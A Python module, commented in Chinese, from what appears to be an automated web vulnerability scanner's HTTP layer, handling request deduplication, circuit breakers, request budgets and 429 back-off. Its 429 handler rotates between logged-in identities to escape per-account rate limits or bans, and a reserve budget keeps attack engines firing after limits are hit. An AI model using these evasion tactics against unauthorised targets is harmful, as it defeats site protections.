    见 docs/records/incidents/2026-09-20-heartbeat-and-buffered-log-hang.md —— 实测：10 分钟
    无请求 + 日志被 MemoryHandler 缓冲 ⇒ 用户以为扫描卡死。
    """
    t0 = _LAST_REQUEST_TS
    if not t0:
        return float("inf")
    return max(0.0, time.time() - t0)


def active_proxy() -> Optional[str]:
    """当前生效的代理（``settings.proxy`` 优先，其次代理池）。

    **自建会话**的调用方（裸 ``aiohttp.ClientSession()``）必须显式把它传进每次请求。
    见 docs/records/incidents/2026-09-20-bare-session-bypass-burp.md —— 真扫实证：裸会话
    不带代理 ⇒ 那部分流量绕过平台代理（归档里出现直连公网 IP 的请求），既不在代理链路里
    留下可见记录，也拿不到代理侧的重试/容错与可视化。
    """
    try:
        return settings.proxy or _pool_active_proxy() or None
    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        return None


# 协议解析错标记：对端回了 `HTTP/2 200 OK` 这类**非 HTTP/1.x 起始行**（或畸形状态行）时，
# aiohttp 抛 `400, message="Bad status line: Expected dot: b'HTTP/2 200 OK'"`。
# 复用同一条被污染的 keep-alive 连接会让整批请求全灭（pornbox 真扫：连续 status 0）。
_PROTO_PARSE_MARKERS = (
    "bad status line", "expected dot", "http/2 ", "invalid http version", "expected hh",
)


def _is_protocol_parse_error(err: BaseException) -> bool:
    """是否为"起始行不可解析"类协议错误（换一条新连接可解）。"""
    text = f"{type(err).__name__} {err}".lower()
    return any(m in text for m in _PROTO_PARSE_MARKERS)


_SELF_INFLICTED_MARKERS = (
    "session is closed",
    "connector is closed",
    "client session is closed",
    "cannot connect to host none",
)


def _is_self_inflicted_error(err: BaseException) -> bool:
    """是否为**扫描器自己**造成的失败（会话/连接被我们自己关掉），而非目标不合作。

    2026-11-04 真实靶场跑批事故（三个靶场独立复现）：租约归零 ⇒ 共享会话被
    `_close_if_unleased` 关掉 ⇒ 调用方仍拿旧引用发请求 ⇒ `Session is closed`
    ⇒ 旧的 `except Exception: note_target_fail(url)` 把**自己的错误**计成目标失败
    ⇒ 0.5s 内连发 27 条 ⇒ 打到阈值 25 ⇒ 熔断 60s ⇒
    `phases_executor` 判 `evidence_starved:breaker` 直接 `return None`
    ⇒ sqli/xss/cmdi/weak_credential/idor 全部 `ran=0 skipped=2`。

    判据只认**明确指向本进程会话状态**的错误文本，不做宽泛匹配：
    误把目标的 5xx/连接重置当成自我错误，会让真·目标故障不再熔断（反向失效）。
    """
    text = f"{type(err).__name__} {err}".lower()
    return any(m in text for m in _SELF_INFLICTED_MARKERS)


def mark_network_activity() -> None:
    """把"平台发起了一次对目标的网络活动"记到心跳时间戳上。

    **覆盖外部工具**（katana / httpx / nuclei / ffuf …）：它们不走 ``_http_request``，
    但同样是对目标的真实请求。
    见 docs/records/incidents/2026-09-20-bare-session-bypass-burp.md —— 不记的话心跳会显示
    "尚未发出请求"，把"工具正在跑"误报成"没有请求"（真扫实证：代理侧历史里近 1 小时
    2131 条流量，而心跳写着"尚未发出请求"——只统计了平台自己的 aiohttp 客户端）。
    """
    global _LAST_REQUEST_TS
    _LAST_REQUEST_TS = time.time()


# ============================================================
# 目标 429 实时降速（2026-09-21，真扫实证驱动）
# ============================================================
# 背景（实测定性）：一轮 pornbox 扫描的 HTTP 归档 216 条异常里 **429 占 70、请求失败 121**，
# 而全局 QPS 仍是 3 ⇒ ①任务卡 240s 超时（13 个）②队列积压（结束时仍有 109 个没跑）
# ③429 限流页被当成"正常基线"⇒ 批量误报。原实现只有 **LLM 侧**认 429
# （ai/v100/rate_limiter.py），**目标侧 429 完全没有反应**。
_TARGET_429: Dict[str, float] = {"last_ts": 0.0, "hits": 0.0, "last_ok_ts": 0.0, "ceiling": 0.0}

# ============================================================
# 请求去重 + 目标失败熔断（2026-09-27 实证驱动）
# ============================================================
# 背景（实测）：一轮 pornbox 扫描 5616 条归档请求里 —— 无响应/失败 3808(67.8%)、
# 被限流 429 1036(18.4%)、完全重复请求 1581(28.2%)、拿到完整页面 0 条。
# 命中率为 0 时继续发请求只是把浪费放大：既打爆目标限流，又撑爆代理进程内存。
# 故加两道闸门：①相同请求短期内只发一次；②某 host 连续失败达阈值即熔断冷却。
#
# ⚠️ 去重**默认关闭**（settings.http_dedup_enabled）：IDOR / 越权类 oracle 会用
# **同一 URL** 换不同身份各打一次来比对差异，纯 URL 去重会把第二身份的请求吞掉
# ⇒ 直接漏报。故去重键含 Cookie，且默认不开；确认场景后再开。
_DEDUP_SEEN: Dict[str, float] = {}
_DEDUP_MAX = 20000
_TARGET_FAIL: Dict[str, Dict[str, float]] = {}

# ============================================================ 去重命中「回放」记录表
# 2026-10-20 新增（修复证据饥饿）。
# 病灶：去重命中时只 `return 0, "[REQUEST-DEDUPLICATED] ...", {}`（见下方
# http_dedup_should_skip 的调用点），而登记侧 _dedup_mark 只存时间戳、从不存响应体
# ⇒ 命中去重时世上没有可回放的东西 ⇒ 引擎拿到"没有证据"而不是"和刚才一样的证据"。
# 靶场里同一 URL 被不同引擎/不同判据反复发是常态（裸 GET 首页基线、爬虫种子、版本探测），
# 后发者一律饿死 ⇒ 工具间接证据饥饿、RECALL 抖动（R4/R5 命中 /cmdi /sqli，R6 全丢）。
#
# 契约（只改返回值，**不改是否出网**）：
#   ① 同键第 2 次请求不再拿哨兵，而是拿到第 1 次记录到的真实 (status, text, headers)；
#   ② 底层网络发送次数仍为 1（去重原意不变）；
#   ③ no_dedup=True 照常真发，不受回放影响；
#   ④ 记录缺失 / 已过期 / 记录本身是哨兵 ⇒ 绝不重放、绝不编造，退回原哨兵语义；
#   ⑤ 有界：条数 ≤ 512、单条正文 ≤ 256 KiB、总字符预算 ≤ 32 MiB（超限宁可不记）。
#   ⑥ TTL 复用 settings.http_dedup_ttl_s（与去重窗口同一口径，禁止第二套 TTL）。
_DEDUP_RESP: Dict[str, tuple] = {}          # key -> (ts, status, text, headers)
_DEDUP_RESP_MAX = 512
_DEDUP_RESP_MAX_CHARS = 262144              # 256 KiB / 条
_DEDUP_RESP_CHAR_BUDGET = 32 * 1024 * 1024  # 32 MiB 总量
_DEDUP_RESP_CHARS = 0                       # 当前占用字符数（近似，只增不减到淘汰时重算）


def _dedup_eligible(method: str, url: str, body) -> bool:
    """是否属于「参与去重/回放」的请求形态（与 http_dedup_should_skip 的白名单同源）。

    只有「无 query 且无 body 的 GET」参与 —— 带 query / 带 body 的是参数化证据请求，
    其定义就是重复观测同一 URL 做 baseline/payload 对照，绝不能被回放顶替。
    """
    try:
        if str(method).upper() != "GET":
            return False
        if body:
            return False
        if urllib.parse.urlsplit(str(url)).query:
            return False
        return True
    except Exception:  # noqa: BLE001
        return False


def _dedup_resp_record(method: str, url: str, body, headers, resp) -> None:
    """请求真实拿到响应后登记「可回放副本」。不合规一律不记（宁缺勿造）。"""
    if not settings.http_dedup_enabled:
        return
    if not _dedup_eligible(method, url, body):
        return
    try:
        if not resp or len(resp) < 2:
            return
        status, text = resp[0], resp[1]
        hdrs = resp[2] if len(resp) > 2 else {}
        # ④ 哨兵/失败绝不入表（否则"回放一个失败"等于伪造证据）
        if status is None:
            return
        try:
            if int(status) <= 0:
                return
        except (TypeError, ValueError):
            return
        body_s = str(text if text is not None else "")
        if len(body_s) > _DEDUP_RESP_MAX_CHARS:
            return       # 超单条上限：宁可不记，也不截断
        key = _req_dedup_key(method, url, body, headers)
        global _DEDUP_RESP_CHARS
        prev = _DEDUP_RESP.get(key)
        if prev is not None:
            _DEDUP_RESP_CHARS -= len(prev[2] or "")
        need = len(body_s)
        if _DEDUP_RESP_CHARS + need > _DEDUP_RESP_CHAR_BUDGET:
            _DEDUP_RESP.pop(key, None)
            return
        _DEDUP_RESP[key] = (time.time(), status, body_s, _CIHeaders(hdrs or {}))
        _DEDUP_RESP_CHARS += need
        # ⑤ 条数有界：LRU 淘汰最旧
        while len(_DEDUP_RESP) > _DEDUP_RESP_MAX:
            oldest = min(_DEDUP_RESP, key=lambda k: _DEDUP_RESP[k][0])
            _DEDUP_RESP_CHARS -= len(_DEDUP_RESP[oldest][2] or "")
            _DEDUP_RESP.pop(oldest, None)
    except Exception:  # noqa: BLE001 - 记录失败绝不阻断请求主流程
        return


def _dedup_replay(method: str, url: str, body=None, headers=None):
    """去重命中时取回放副本；无/过期/失效 ⇒ None（调用方退回原哨兵语义）。

    TTL 取自 settings.http_dedup_ttl_s —— 与去重窗口**同一口径**，
    否则会出现「去重已放行但回放仍在用旧数据」的第二套时间语义。
    """
    if not settings.http_dedup_enabled:
        return None
    if not _dedup_eligible(method, url, body):
        return None
    try:
        key = _req_dedup_key(method, url, body, headers)
        rec = _DEDUP_RESP.get(key)
        if not rec:
            return None
        ts, status, text, hdrs = rec
        ttl = float(settings.http_dedup_ttl_s or 600)
        if time.time() - float(ts) >= ttl:
            return None          # ④ 过期不回放
        from vulnclaw.engines.base import is_transport_sentinel
        if is_transport_sentinel(status, text):
            return None          # ④ 记录本身是哨兵 ⇒ 不回放
        return int(status), str(text), _CIHeaders(hdrs or {})   # headers 拷贝，防调用方改写
    except Exception:  # noqa: BLE001
        return None


def _req_dedup_key(method: str, url: str, body, headers) -> str:
    """去重键：方法 + URL + body + Cookie（含身份，避免误吞换身份的对比请求）。"""
    import hashlib
    cookie = ""
    for k, v in (headers or {}).items():
        if str(k).lower() == "cookie":
            cookie = str(v)
            break
    raw = "%s|%s|%s|%s" % (str(method).upper(), str(url), body or "", cookie)
    return hashlib.sha1(raw.encode("utf-8", "replace")).hexdigest()


def http_dedup_should_skip(method: str, url: str, body=None, headers=None) -> bool:
    """相同请求（同方法/URL/body/Cookie）在 TTL 内已发过 ⇒ True（应跳过）。"""
    if not settings.http_dedup_enabled:
        return False
    # 2026-10-18：白名单制 —— 只有「无 query 且无 body 的 GET」参与去重。
    # 语义依据：去重本为保护 crawl/路径发现（recon 的 ffuf/rad 会重复命中同路径）；
    # 而带 query 或带 body 的请求是参数化证据请求，其定义就是「重复观测同一 URL
    # 以获得 baseline/payload 对照」。把后者也去重 ⇒ gate 与三变差分拿到
    # status=0 哨兵串 ⇒ check() 在 L0 门禁处 0.0s 返回 None（实测 14+ 行 duration=0.0）。
    # 侧证：engines/ 下 196 处未传 no_dedup 的 async_get 全是 payload/证据请求，
    # 静态只能识别其中 31.6%（其余 68% 是裸 URL 变量）⇒ 逐个加 no_dedup 不可行。
    try:
        if str(method).upper() != 'GET':
            return False
        _q = urllib.parse.urlsplit(str(url)).query
        if _q or body:
            return False
    except Exception:  # noqa: BLE001
        return False
    try:
        key = _req_dedup_key(method, url, body, headers)
        now = time.time()
        ttl = float(settings.http_dedup_ttl_s or 600)
        if key in _DEDUP_SEEN and now - _DEDUP_SEEN[key] < ttl:
            return True
        # 2026-10-18：只查不写。原实现是「查+写」一体 —— 失败请求同样被登记，
        # 于是一次网络抖动后，同请求在整个 TTL 内全被跳过（同族第二个缺陷）；
        # 且证据/探针请求（反射 gate、三变差分）被换成 status=0 哨兵串，
        # 引擎拿不到真实响应 ⇒ check() 在 L0 门禁处 0.0s 返回 None。
        # 登记改由 _dedup_mark 在请求真实拿到响应后执行，失败不登记 ⇒ 下次重发。
    except Exception:  # noqa: BLE001
        return False
    return False


def _dedup_mark(method: str, url: str, body=None, headers=None) -> None:
    """请求真实发出并拿到响应后才登记去重（2026-10-18）。

    与 http_dedup_should_skip 拆成 check / mark 两步：
      - should_skip 只读表，绝不写表；
      - 只有走到真实发请求且拿到 _result 的路径才 mark。
    失败（超时/拒连/协议错/重试耗尽）不 mark ⇒ 下一轮同请求会真发，
    彻底消除「一次抖动废掉整个 TTL」与「证据请求被哨兵替换」两类缺陷。
    去重收益仍在：第 3 次及以后的重复请求照样被跳过。
    """
    if not settings.http_dedup_enabled:
        return
    try:
        key = _req_dedup_key(method, url, body, headers)
        _DEDUP_SEEN[key] = time.time()
        if len(_DEDUP_SEEN) > _DEDUP_MAX:  # 淘汰最旧的一半，防内存膨胀
            for k in sorted(_DEDUP_SEEN, key=_DEDUP_SEEN.get)[:_DEDUP_MAX // 2]:
                _DEDUP_SEEN.pop(k, None)
    except Exception:  # noqa: BLE001
        return


def _is_loopback_host(host: str) -> bool:
    """本机回环目标判定（失败熔断豁免用，2026-10-17）。

    靶场/本地服务不存在"目标挂掉"语义，对它熔断只会制造假阴性。
    """
    h = str(host or "").strip().lower()
    if not h:
        return False
    return (h.startswith("127.") or h == "::1" or h == "localhost"
            or h.startswith("localhost:") or h == "[::1]")


def _target_host(url: str) -> str:
    try:
        return (urllib.parse.urlparse(str(url)).hostname or "").lower()
    except Exception:  # noqa: BLE001
        return ""


def http_breaker_tripped(url: str) -> bool:
    """该 host 是否已因连续失败进入熔断冷却（冷却期内请求应直接短路）。"""
    host = _target_host(url)
    if not host:
        return False
    st = _TARGET_FAIL.get(host)
    if not st:
        return False
    return time.time() < float(st.get("until", 0.0))


def http_breaker_remaining(url: str) -> float:
    st = _TARGET_FAIL.get(_target_host(url)) or {}
    return max(0.0, float(st.get("until", 0.0)) - time.time())


def reset_http_breaker(host: str = "") -> None:
    """重置目标失败熔断器（与 `reset_http_budget` 对称的诊断/测试接口，无行为变更）。

    见 docs/records/incidents/2026-09-30-target-fail-breaker-host-key.md —— `_TARGET_FAIL`
    是**进程级**全局且键**仅 hostname、不含端口** ⇒ 同一主机的不同端口/多轮扫描共享同一个
    熔断状态，而切目标时只有 `get_shared_session` 会顺手清**预算**、熔断器**没有**任何
    重置入口（实测：一个用例发 ~150 个 404 就打到 60s 冷却 ⇒ 后续同主机用例全部被
    `[REQUEST-BREAKER]` 短路、lab 收到 0 请求 ⇒ "单跑过、批量挂"）。
    """
    try:
        if host:
            _TARGET_FAIL.pop(_target_host(host), None)
        else:
            _TARGET_FAIL.clear()
    except Exception:  # noqa: BLE001 - 重置失败绝不影响调用方
        pass


def note_target_fail(url: str) -> None:
    """请求失败（无响应/异常）计数；连续达阈值 ⇒ 该 host 熔断冷却。"""
    host = _target_host(url)
    if not host:
        return
    # 2026-10-17 回环豁免：本机回环目标不参与失败熔断。
    # WHY：实测靶场扫描时，AI 限流冷却（全局限流，与目标无关）期间发起的请求被计为
    # 失败 ⇒ 连续 25 次即熔断 ⇒ 后续引擎请求全被 [REQUEST-BREAKER] 跳过 ⇒
    # findings 从 43 掉到 4。这是 feedback loop：限流导致请求失败，失败触发熔断，
    # 熔断放大失败。本地靶场不存在"目标挂掉"语义，熔断对它只制造假阴性。
    if _is_loopback_host(host):
        return
    now = time.time()
    st = _TARGET_FAIL.setdefault(host, {"fails": 0.0, "until": 0.0})
    if now < float(st.get("until", 0.0)):
        return
    st["fails"] = float(st.get("fails", 0.0)) + 1.0
    threshold = float(settings.http_breaker_fail_threshold or 25)
    if st["fails"] >= threshold:
        cooldown = float(settings.http_breaker_cooldown_s or 60)
        st["until"] = now + cooldown
        st["fails"] = 0.0
        logger.warning(
            f"🛑 [失败熔断] {host} 连续失败达 {threshold:.0f} 次 → 冷却 {cooldown:.0f}s，"
            f"期间请求直接跳过（避免空转）")


def note_target_success(url: str) -> None:
    """成功/有响应 ⇒ 清零该 host 的连续失败计数（熔断自愈）。"""
    host = _target_host(url)
    if host and host in _TARGET_FAIL:
        _TARGET_FAIL[host]["fails"] = 0.0


# ------------------------------------------------------------
# 单目标请求预算（2026-09-27）：多目标扫描时给请求数封顶
# ------------------------------------------------------------
_HTTP_REQ_COUNT: Dict[str, int] = {}

# ------------------------------------------------------------
# 核心攻击引擎保底池（2026-11-04，A3/Wave2）：常规预算耗尽后仍为核心引擎保留
# 最后份额（档位预算的 _BUDGET_FLOOR_RATIO），保底池也耗尽才真正拦截。
# 事故：Altoro 实测弱口令真值线（/login 等，admin/admin）被「预算耗尽」拦一次
# 没打出去 ⇒ 检出率虚低。硬边界：显式静态封顶（explicit>0）下保底**禁用**
# ——静态值是用户意图的绝对上限，保底池绝不突破硬上限；仅在纯自动分档模式
# （auto 开且 explicit<=0）生效。名单窄：只含直接打漏洞的引擎。
# ------------------------------------------------------------
_CORE_ATTACK_ENGINES = frozenset({
    "sqli", "xss", "cmdi", "weak_credential", "idor", "log4shell", "deserialization",
})
_BUDGET_FLOOR_RATIO = 0.12  # 保底份额 = 档位预算的 12%（10-15% 中位）
_HTTP_FLOOR_COUNT: Dict[str, int] = {}  # host -> 保底份额已消耗数


def reset_http_budget(host: str = "") -> None:
    """重置请求预算计数（切换扫描目标时调用）。host 为空则全清。"""
    if host:
        _HTTP_REQ_COUNT.pop(_target_host(host), None)
        _HTTP_FLOOR_COUNT.pop(_target_host(host), None)
    else:
        _HTTP_REQ_COUNT.clear()
        _HTTP_FLOOR_COUNT.clear()


def _count_http_request(url: str) -> None:
    host = _target_host(url)
    if host:
        _HTTP_REQ_COUNT[host] = _HTTP_REQ_COUNT.get(host, 0) + 1


# 2026-10-23（R25 归因）：本机回环目标豁免「请求预算闸」。
#
# 事故（R25 实测，报告 20261023_013341）：127.0.0.1 的自动分档预算 16000 在 01:26:59 烧穿，
# 之后 phases_executor.py::_mark_budget_exhausted 置全局收尾标志 ⇒ _sweep_budget_exhausted_tasks
# 把队列剩余 30 个任务一律记 coverage=skipped(budget_exhausted) 并出队。被扫掉的正是 /xss-attr、
# /notes、/xss-filter、/ssrf-blind、/sqli-db2 等真值表端点 ⇒ 检出率 95.8%(R24) → 88.9%(R25)。
#
# 语义：速率限制（_global_rate_limit）早已对回环豁免（本文件 async_get 发包区 :2835），理由是
# 「靶场/本地服务不存在被打崩或被封禁的语义」。请求预算闸是同一类保护（防对单一外部资产过载），
# 对**本地授权靶场**同样不成立：16000 次请求对 localhost 零成本，而预算耗尽会触发整轮提前收尾、
# 把尚未执行的任务批量判死 —— 保护机制反而成了覆盖率杀手。
#
# 不豁免的情形：HTTP_MAX_REQUESTS_PER_TARGET > 0 是**用户显式静态封顶**（非自动分档），
# 属于有意的压测/取证约束 ⇒ 继续生效，保留可复现的封顶能力。
def _budget_host_exempt(url: str) -> bool:
    """该目标的请求预算闸是否被豁免（本机回环 + 未显式静态封顶）。

    只豁免**自动分档**预算；`http_max_requests_per_target > 0` 的静态硬上限
    （用户显式封顶）继续生效，保留可复现的限流取证能力。
    """
    try:
        if int(settings.http_max_requests_per_target or 0) > 0:
            return False
    except Exception:  # noqa: BLE001 - 读配置失败 ⇒ 按不豁免保守处理
        return False
    try:
        return _is_loopback_host(_target_host(url))
    except Exception:  # noqa: BLE001
        return False


def _budget_floor_applies(url: str) -> bool:
    """保底池是否适用（纯自动分档模式：auto 开且无静态硬上限）。

    显式静态封顶（explicit > 0）下保底禁用：静态值是用户意图的绝对上限，
    保底池绝不突破硬上限。
    """
    try:
        if int(settings.http_max_requests_per_target or 0) > 0:
            return False
        return bool(settings.http_budget_auto_enabled)
    except Exception:  # noqa: BLE001 - 读配置失败 ⇒ 保底不适用（保守）
        return False


def _budget_floor_limit(budget: int) -> int:
    """保底份额大小：档位预算的 12%，至少 1 次请求。"""
    return max(1, int(round(budget * _BUDGET_FLOOR_RATIO)))


def http_budget_exhausted(url: str, engine: str = "") -> bool:
    """该 host 是否已用尽单目标请求预算（0/负 = 不限制）。

    engine 为核心攻击引擎且保底池适用时：常规耗尽后仍放行，直到保底份额
    （_budget_floor_limit）也消耗完毕。其余情形与既有语义完全一致。
    """
    if _budget_host_exempt(url):
        return False
    budget = effective_http_budget(url)
    if budget <= 0:
        return False
    host = _target_host(url)
    if not host:
        return False
    if _HTTP_REQ_COUNT.get(host, 0) >= budget:
        if (
            str(engine or "").strip().lower() in _CORE_ATTACK_ENGINES
            and _budget_floor_applies(url)
            and _HTTP_FLOOR_COUNT.get(host, 0) < _budget_floor_limit(budget)
        ):
            return False  # 保底池尚有份额 ⇒ 核心引擎放行
        return True
    return False


# ------------------------------------------------------------
# 按目标规模自动分档预算（2026-09-27）
# ------------------------------------------------------------
# 小站给 300 就够，大站（5 万+ 场景页的 SPA）给 3000 反而必然漏。
# 分档依据 = recon/爬虫上报的**已发现端点数**；未上报时取最小档（保守起步）。
_TARGET_SCALE: Dict[str, int] = {}      # host -> 已发现端点数
_TIERS_CACHE: Optional[list] = None


def note_target_scale(host_or_url: str, assets: int) -> None:
    """recon/爬虫上报该目标已发现端点数。只增不减（多轮爬取取最大值）。"""
    try:
        host = _target_host(host_or_url) or str(host_or_url).lower()
        if not host:
            return
        n = int(assets or 0)
        if n > int(_TARGET_SCALE.get(host, 0) or 0):
            _TARGET_SCALE[host] = n
    except Exception:  # noqa: BLE001 - 分档上报失败绝不影响主流程
        pass


def _parse_budget_tiers() -> list:
    """解析 HTTP_BUDGET_TIERS（JSON 数组，元素 {"max_assets":N,"budget":M}）。

    按 max_assets 升序，max_assets=-1 为"之上全部"兜底档（排最后）。
    配置缺失/格式错 ⇒ 返回空列表 ⇒ 回落静态预算（绝不因配置问题中断扫描）。
    """
    global _TIERS_CACHE
    if _TIERS_CACHE is not None:
        return _TIERS_CACHE
    tiers = []
    try:
        import json as _json
        raw = str(settings.http_budget_tiers or "").strip()
        if raw:
            parsed = _json.loads(raw)
            if isinstance(parsed, list):
                for item in parsed:
                    if not isinstance(item, dict):
                        continue
                    ma = int(item.get("max_assets", 0))
                    bg = int(item.get("budget", 0))
                    if bg > 0:
                        tiers.append((ma, bg))
                tiers.sort(key=lambda x: (x[0] < 0, x[0]))
    except Exception:  # noqa: BLE001
        tiers = []
    _TIERS_CACHE = tiers
    return tiers


def effective_http_budget(url: str) -> int:
    """该 host 生效的请求预算：自动分档优先，否则静态预算。

    兜底链（务必不出错）：任何异常 → 回落 `http_max_requests_per_target`；
    静态值 > 0 时作为**硬上限**（min）防止分档失控。
    """
    try:
        explicit = int(settings.http_max_requests_per_target or 0)
        if not settings.http_budget_auto_enabled:
            return explicit
        tiers = _parse_budget_tiers()
        if not tiers:
            return explicit
        host = _target_host(url)
        assets = int(_TARGET_SCALE.get(host, 0) or 0)
        chosen = tiers[-1][1]
        for ma, bg in tiers:
            if ma < 0 or assets <= ma:
                chosen = bg
                break
        if explicit > 0:
            chosen = min(chosen, explicit)
        return chosen
    except Exception:  # noqa: BLE001
        return int(settings.http_max_requests_per_target or 0)


def http_budget_stats() -> Dict[str, int]:
    """各 host 已发请求数（诊断用）。"""
    return dict(_HTTP_REQ_COUNT)


def target_429_stats() -> Dict[str, float]:
    """429 降速计数器（诊断用）。"""
    return dict(_TARGET_429)


def note_target_ok() -> None:
    """**429 降速后的自动回升（AIMD）**：连续 `target_429_recover_s` 秒无 429 就往上抬。

    为什么需要：降速只减不增 ⇒ 一次瞬时限流会把全局 QPS 永久压在地板（0.5），
    整轮都在爬。现在按 AIMD（加性增、乘性减）慢慢恢复，上限＝初始 RPS。
    调用点在 `_http_request` 的成功路径（status < 400），开销只有一次比较。
    """
    try:
        now = time.time()
        last_429 = float(_TARGET_429.get("last_ts") or 0.0)
        if not last_429:
            return
        recover_s = float(settings.target_429_recover_s or 60)
        if now - last_429 < recover_s:
            return
        if now - float(_TARGET_429.get("last_ok_ts") or 0.0) < 5.0:  # 每 5s 最多抬一次
            return
        ceiling = float(_TARGET_429.get("ceiling") or 0.0) or float(settings.rps or 3)
        cur = float(getattr(_global_rate_limit, "rate", 0) or 0)
        if cur >= ceiling:
            return
        step = float(settings.target_429_recover_step or 0.25)
        new_qps = min(ceiling, max(cur * (1.0 + step), cur + 0.1))
        _global_rate_limit.rate = new_qps
        _TARGET_429["last_ok_ts"] = now
        logger.info(f"🐇 [429 回升] 已 {now - last_429:.0f}s 无 429 → 全局 QPS {cur:.2f} → {new_qps:.2f}")
        try:
            loop = asyncio.get_running_loop()
        except RuntimeError:
            loop = None
        if loop is not None:
            loop.create_task(_global_rate_limit.set_qps(new_qps))
    except Exception:  # noqa: BLE001 - 回升逻辑失败绝不影响请求
        pass


def note_target_429(url: str = "") -> None:
    """目标返回 429（限流）时**实时降速**：每 5s 最多反应一次，全局 QPS 减半（地板 0.5）。

    同步上下文也能工作：直接改 `_global_rate_limit.rate`（限流器下一轮取令牌即生效），
    并尽力在事件循环里 `set_qps` 让底层限流器同步。任何异常静默（绝不因降速逻辑影响主流程）。
    """
    now = time.time()
    try:
        if now - float(_TARGET_429.get("last_ts") or 0.0) < 5.0:
            return
        _TARGET_429["last_ts"] = now
        _TARGET_429["hits"] = float(_TARGET_429.get("hits") or 0.0) + 1.0
        cur = float(getattr(_global_rate_limit, "rate", 0) or 0)
        if cur <= 0:
            cur = float(settings.rps or 3)
        if not _TARGET_429.get("ceiling"):
            _TARGET_429["ceiling"] = cur  # 记录初始档位，供 AIMD 回升时作为上限
        _floor = float(settings.target_429_qps_floor or 2.0)
        new_qps = max(_floor, cur * 0.7)
        _global_rate_limit.rate = new_qps
        # 2026-09-25：指纹型 429 降速治不了，但"换身份"能逃逸单账户限流/封禁。
        # 每次 429 尽量切到另一个已登录角色（user1/user2…），与降速并行，互不阻塞。
        rotate_shared_identity()
        logger.warning(
            f"🐢 [429 降速] 目标限流（第 {int(_TARGET_429['hits'])} 次）→ "
            f"全局 QPS {cur:.2f} → {new_qps:.2f}（已尝试切换身份；url={str(url)[:70]}）"
        )
        try:
            loop = asyncio.get_running_loop()
        except RuntimeError:
            loop = None
        if loop is not None:
            loop.create_task(_global_rate_limit.set_qps(new_qps))
    except Exception:  # noqa: BLE001 - 降速逻辑失败绝不影响请求
        pass


# ============================================================
# ------------------------------------------------------------
# HTTP 限流桶反馈闭环 + 可观测（2026-10-22，任务 G）
# ------------------------------------------------------------
# 病灶：HTTP 桶（"http_target"）的 record_success/record_failure 全仓唯一调用点在
# phases_executor.py 且传 current_model（LLM 桶）⇒ HTTP 桶永远收不到反馈，qps 既不因
# 目标变慢而降、也不因顺畅而恢复；同时本文件曾有两处直改 _global_rate_limit.rate，
# 改的是代理属性而非 impl 内部 _model_qps ⇒ 降速/回升对真实发包零影响（已改 property）。
# 现补：2xx/3xx 只累加成功计数（不走 AIMD 抬升）；429/5xx 累加失败并温和降速。
def _http_bucket_qps_floor() -> float:
    """HTTP 桶降速地板：操作者配置 RPS 的一半，绝不低于 0.5。"""
    try:
        return max(0.5, round(float(settings.rps or 3.0) * 0.5, 3))
    except Exception:  # noqa: BLE001
        return 0.5


def _http_bucket_feedback(url: str, status) -> None:
    """按响应状态给 HTTP 桶记账（只计数 + 429/5xx 温和降速）。

    刻意不调用 impl.record_success：AdaptiveRateLimiter.record_success 在成功率 >0.9
    时会把 qps ×1.5 抬升，那是 LLM 桶的 AIMD 语义；HTTP 目标侧共用会在一次顺畅的
    资产普查后把发包速率翻倍，突破操作者配置口径。
    """
    try:
        # _http_stats 挂在**代理层**（_RateLimiter 实例）而非 impl 上：impl 是懒加载的
        # AdaptiveRateLimiter，首次 acquire 前为 None；计数器必须立即可见。
        _stats = getattr(_global_rate_limit, "_http_stats", None)
        if not isinstance(_stats, dict):
            return
        try:
            _st = int(status or 0)
        except Exception:  # noqa: BLE001
            _st = 0
        if _st == 429 or _st >= 500:
            _stats["failure"] += 1
            _cur = float(getattr(_global_rate_limit, "rate", 0.0) or 0.0)
            if _cur > 0:
                _new = max(_http_bucket_qps_floor(), round(_cur * 0.7, 3))
                if _new < _cur:
                    _global_rate_limit.rate = _new
        elif _st > 0:
            _stats["success"] += 1
    except Exception:  # noqa: BLE001 - 记账失败绝不影响请求
        pass


def http_rate_limit_stats() -> Dict[str, float]:
    """HTTP 限流桶可观测快照（诊断/报告用，只读）。"""
    _stats = dict(getattr(_global_rate_limit, "_http_stats", {}) or {})
    try:
        _rps = float(settings.rps or 0.0)
    except Exception:  # noqa: BLE001
        _rps = 0.0
    return {
        "qps": float(getattr(_global_rate_limit, "rate", 0.0) or 0.0),
        "rps_configured": _rps,
        "qps_floor": _http_bucket_qps_floor(),
        "acquire": float(_stats.get("acquire", 0) or 0),
        "wait_s": float(_stats.get("wait_s", 0.0) or 0.0),
        "success": float(_stats.get("success", 0) or 0),
        "failure": float(_stats.get("failure", 0) or 0),
    }


def http_request_count(host: str) -> int:
    """该 host 累计发出的 HTTP 请求数（诊断用）。"""
    _h = str(host or "").strip()
    if _h and "://" not in _h:
        _h = "http://" + _h
    return int(_HTTP_REQ_COUNT.get(_target_host(_h), 0))


# ============================================================
# 过程文件瘦身（2026-09-21，用户反馈"过程文件太多"）
# ============================================================
def _runtime_cache_dir() -> str:
    root = os.path.dirname(os.path.dirname(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__)))))
    return os.path.join(root, "_runtime_cache")


def iter_report_archives(reports_dir) -> list:
    """列出所有扫描报告归档 zip —— **含滚动归档** `reports_archive.<n>.zip`。

    2026-10-05：归档轮转（`compact_runtime_artifacts` 的 reports 分支 +
    `_roll_if_oversize`）会把冷 `report_*` **全量**收进 zip，滚动后还会出现带编号的
    归档文件。消费方只 glob 活目录会**静默丢掉全部历史报告**——
    实测 `live_report_json = 0` / `archived_report_json = 13`（数据在，只是没人读）。
    """
    try:
        return sorted(p for p in Path(str(reports_dir)).glob("reports_archive*.zip")
                      if p.is_file())
    except OSError:
        return []


def list_archived_report_names(reports_dir) -> list:
    """归档 zip 内的报告条目名（只列名字，不读内容）。"""
    import zipfile as _zip

    names: list = []
    for zp in iter_report_archives(reports_dir):
        try:
            with _zip.ZipFile(zp) as z:
                names.extend(n for n in z.namelist()
                             if n.endswith(".json")
                             and "report_" in os.path.basename(n))
        except Exception as exc:  # noqa: BLE001 - 容错但**不静默**：归档损坏必须可见
            logger.warning(f"⚠️ 报告归档不可读 {zp.name}: {type(exc).__name__}: {exc}")
    return names


def read_archived_report_text(reports_dir, name: str) -> Optional[str]:
    """按条目名从任意归档 zip 读报告原文；读不到返回 `None`。

    只接受**裸条目名**（与 `os.path.basename` 相同），不接受路径片段 —— 否则这个
    函数会退化成"任意读取 zip 内成员"的口子（同 `validate_safe_filename_fragment`
